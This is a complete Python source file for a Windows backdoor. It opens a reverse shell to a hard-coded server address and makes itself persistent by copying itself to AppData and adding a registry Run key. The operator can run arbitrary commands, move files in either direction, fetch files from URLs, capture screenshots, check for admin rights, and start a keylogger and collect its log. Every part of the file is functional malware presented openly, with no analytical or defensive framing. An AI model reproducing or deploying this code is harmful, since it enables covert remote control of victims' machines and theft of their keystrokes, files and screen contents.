#!/usr/bin/env python3
import socket
import subprocess
import json
import time
import os
import shutil
import sys
import base64
import requests
import ctypes
import threading
from mss import mss
import keylogger

SERVER_HOST = "192.168.95.133"
SERVER_PORT = 54321
RECONNECT_DELAY = 20
KEYLOGGER_PATH = os.path.join(os.environ.get("appdata", ""), "keylogger.txt")
PERSISTENT_PATH = os.path.join(os.environ.get("appdata", ""), "BackDoor.exe")


def reliable_send(data):
    json_data = json.dumps(data)
    sock.sendall(json_data.encode("utf-8"))


def reliable_recv():
    json_data = ""
    while True:
        try:
            chunk = sock.recv(1024)
            if not chunk:
                raise ConnectionError("Connection closed")
            json_data += chunk.decode("utf-8")
            return json.loads(json_data)
        except ValueError:
            continue


def download(url):
    response = requests.get(url)
    file_name = url.split("/")[-1] or "downloaded_file"
    with open(file_name, "wb") as out_file:
        out_file.write(response.content)


def connection():
    while True:
        try:
            sock.connect((SERVER_HOST, SERVER_PORT))
            shell()
            break
        except (socket.error, ConnectionError):
            time.sleep(RECONNECT_DELAY)


def screenshot():
    with mss() as screenshot_instance:
        screenshot_instance.shot(output="monitor-1.png")


def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except Exception:
        return False


def shell():
    while True:
        try:
            command = reliable_recv()
        except ConnectionError:
            break

        if command == "q":
            try:
                os.remove(KEYLOGGER_PATH)
            except Exception:
                pass
            break

        elif command[:2] == "cd" and len(command) > 1:
            try:
                os.chdir(command[3:])
            except Exception:
                pass

        elif command[:8] == "download":
            try:
                with open(command[9:], "rb") as file:
                    reliable_send(base64.b64encode(file.read()).decode("utf-8"))
            except Exception as exc:
                reliable_send(str(exc))

        elif command[:6] == "upload":
            try:
                with open(command[7:], "wb") as fin:
                    result = reliable_recv()
                    fin.write(base64.b64decode(result.encode("utf-8")))
            except Exception as exc:
                reliable_send(str(exc))

        elif command[:3] == "get":
            try:
                download(command[4:])
                reliable_send("[+] Downloaded file from URL")
            except Exception:
                reliable_send("[!!] Download failed")

        elif command[:5] == "start":
            try:
                subprocess.Popen(command[6:], shell=True)
                reliable_send("[+] Started")
            except Exception:
                reliable_send("[!!] Failed to start")

        elif command[:10] == "screenshot":
            try:
                screenshot()
                with open("monitor-1.png", "rb") as sc:
                    reliable_send(base64.b64encode(sc.read()).decode("utf-8"))
                os.remove("monitor-1.png")
            except Exception:
                reliable_send("[!!] Failed to take screenshot")

        elif command[:5] == "check":
            reliable_send("Administrator" if is_admin() else "User Privileges")

        elif command[:12] == "keylog_start":
            t1 = threading.Thread(target=keylogger.start, daemon=True)
            t1.start()

        elif command[:11] == "keylog_dump":
            try:
                with open(KEYLOGGER_PATH, "r", encoding="utf-8", errors="ignore") as fn:
                    reliable_send(fn.read())
            except Exception as exc:
                reliable_send(str(exc))

        else:
            try:
                proc = subprocess.Popen(
                    command,
                    shell=True,
                    stdout=subprocess.PIPE,
                    stderr=subprocess.PIPE,
                    stdin=subprocess.PIPE,
                )
                result = proc.stdout.read() + proc.stderr.read()
                reliable_send(result.decode("utf-8", errors="ignore"))
            except Exception:
                reliable_send("[!!] Could not execute that command")


def create_persistence():
    try:
        if not os.path.exists(PERSISTENT_PATH):
            shutil.copyfile(sys.executable, PERSISTENT_PATH)
            subprocess.call(
                'reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Backdoor /t REG_SZ /d "' + PERSISTENT_PATH + '"',
                shell=True,
            )
    except Exception:
        pass


if __name__ == "__main__":
    create_persistence()
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    connection()
    sock.close()
